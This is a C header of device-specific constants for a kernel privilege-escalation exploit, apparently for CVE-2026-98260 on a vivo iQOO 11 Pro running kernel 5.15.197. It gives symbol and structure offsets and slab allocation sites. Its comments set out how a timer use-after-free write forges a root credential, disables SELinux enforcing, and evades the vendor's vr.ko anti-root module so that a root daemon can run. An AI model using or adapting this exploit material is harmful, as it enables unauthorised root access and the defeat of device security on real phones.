/*
 * PD2254 (iQOO 11 Pro) — CVE-2026-98260 target constants.
 *
 * Kernel: 5.15.197-gfdd366a15376-dirty (running build)
 * Source: boot image dump (kernel_b.bin).
 *
 * Generated from:
 *   - ghostlock-extract (kallsyms) on kernel_b.bin
 *   - the kernel's own BTF (cred / task_struct / k_itimer / tracepoint)
 *   - vr.ko disassembly (vivo anti-root)
 */
#ifndef PD2254_OFFSETS_H
#define PD2254_OFFSETS_H

#define PD2254_RELEASE "5.15.197-gfdd366a15376-dirty"

/* Linking base of _text without the KASLR slide. */
#define PD2254_KIMAGE_TEXT_BASE 0xffffffc008000000ULL
/* Convert a _text-relative symbol offset to its un-slid virtual address. */
#define PD2254_SYM_VA(off) (PD2254_KIMAGE_TEXT_BASE + (off))

/* ------------------------------------------------------------------------- */
/* Kernel symbols, relative to _text                                         */
/* ------------------------------------------------------------------------- */
#define OFF_SELINUX_ENFORCING    0x3181e58ULL  /* selinux_state */
/*
 * struct selinux_state on the running build (live BTF, size 0x88):
 *
 *   +0x00 enforcing (bool)            +0x08 policycap[5] nnp_nosuid_transition
 *   +0x01 checkreqprot (bool)         +0x09 policycap[6] genfs_seclabel_symlinks
 *   +0x02 initialized (bool)          +0x0a policycap[7] ioctl_skip_cloexec
 *   +0x03 policycap[] (8 x bool):     +0x0b android_netlink_route
 *     [0] network_peer_controls       +0x0c android_netlink_getneigh
 *     [1] open_perms                  +0x10 status_page
 *     [2] extended_socket_class       +0x18 status_lock
 *     [3] always_check_network        +0x48 avc
 *     [4] cgroup_seclabel             +0x50 policy
 *                                     +0x58 policy_mutex
 *
 * The names above are the order of selinux_policycap_names[] in this
 * vmlinux (verified against the local .rodata pointer table).
 *
 * Every bool is tested with a bit-0 test (ldarb/tbnz in
 * security_policycap_supported and check_nnp_nosuid), so a non-zero but
 * even byte still reads as false.  The write primitive plants a page
 * address here, therefore byte 0 must be 0 (enforcing off) and byte 2 must
 * be odd (initialized true).  +8/+9 are not written by the enforcing plant;
 * if they are zero, check_nnp_nosuid() skips avc_has_perm and falls back to
 * security_bounded_transition(), which rejects kernel -> shell and makes
 * execve() of the nosuid /data/local/tmp/ksud fail with EACCES.
 */
#define OFF_INIT_USER_NS         0x2fc1110ULL
#define OFF_INIT_UCOUNTS         0x2dc4800ULL
#define OFF_INIT_GROUPS          0x2dc4338ULL

/* ------------------------------------------------------------------------- */
/* task_struct                                                               */
/* ------------------------------------------------------------------------- */
#define TASK_CRED                0x798u
#define TASK_REAL_CRED           0x790u
#define TASK_SECCOMP             0x860u
#define TASK_COMM                0x7a8u

/* ------------------------------------------------------------------------- */
/* struct cred (5.15 uses atomic_t usage, so uid is at +4)                   */
/* ------------------------------------------------------------------------- */
#define CRED_SIZE                0xb0u
#define CRED_UID                 0x4u
#define CRED_EUID                0x14u
/*
 * Offset of the forged cred from the stale timerqueue_node.
 *
 * mode 2 makes rb_erase() write the node's parent-colour word to
 * task->cred.  With cred == node the 24-byte rb_node covers cred
 * 0x00..0x17: uid (+0x4) and euid (+0x14) become kernel-pointer halves
 * and need extra zero plants.  Placing the cred at node+0x18 puts every
 * rb_node field before cred+0x0, so uid, euid, fsuid and fsgid are the
 * zero payload bytes and no repair plant is needed.  gid/suid still get
 * the rb_change_child pointer at cred+0x8; neither is used by exec or
 * by vr.ko.
 */
#define CRED_FAKE_SHIFT          0x18u
#define CRED_CAP_INHERITABLE     0x28u
#define CRED_CAP_PERMITTED       0x30u
#define CRED_CAP_EFFECTIVE       0x38u
#define CRED_CAP_BSET            0x40u
#define CRED_CAP_AMBIENT         0x48u
#define CRED_SECURITY            0x78u
#define CRED_USER                0x80u
#define CRED_USER_NS             0x88u
#define CRED_UCOUNTS             0x90u
#define CRED_GROUP_INFO          0x98u

/* ------------------------------------------------------------------------- */
/* struct k_itimer                                                           */
/* ------------------------------------------------------------------------- */
#define KITIMER_SIZE             0x108u
#define KITIMER_IT_CPU_NODE      0x78u   /* queued timerqueue_node */

/* ------------------------------------------------------------------------- */
/* tracefs kmem call sites (site & 0x1fffff)                                 */
/* ------------------------------------------------------------------------- */
/* Instruction after the bl to kmem_cache_alloc, derived from the 5.15.197
 * boot.img (BL at 0x2b41d0 -> kmem_cache_alloc 0x5a30fc). */
#define TIMER_ALLOC_SITE_VA      0xffffffc0082b41d4ULL  /* do_timer_create */
#define TIMER_ALLOC_LOW21        0xb41d4ULL
#define TASK_ALLOC_LOW21         0x150c74ULL
#define TASK_ALLOC_BYTES         0x1480u                /* sizeof(task_struct) */
#define TIMER_ALLOC              KITIMER_SIZE           /* 0x108 */

/* ------------------------------------------------------------------------- */
/* vivo vr.ko policy for this build                                          */
/* ------------------------------------------------------------------------- */
/*
 * PD2254 5.15.197 vr.ko does NOT register a __tracepoint_sys_exit probe.
 * Relocation-verified hooks on this build are kprobes on module_memfree,
 * avc_has_perm and kallsyms_lookup_name plus one initcall_finish tracepoint;
 * the only cred check is sub_19FC (cs_isroot), reached from the patched
 * alloc/free trampolines, and it never reads cred->security. No task+0x2c
 * tag store and no commit_creds hook exist here.
 *
 * The old "disarm sys_exit" plant was removed on 2026-11-01: the local
 * vmlinux shows __tracepoint_sys_exit.funcs at +0x40 and already NULL, so
 * the write was a no-op that only cost a UAF plant (and one regression
 * where mode 0 wrote a page pointer there and panicked every sys_exit).
 */

#endif /* PD2254_OFFSETS_H */
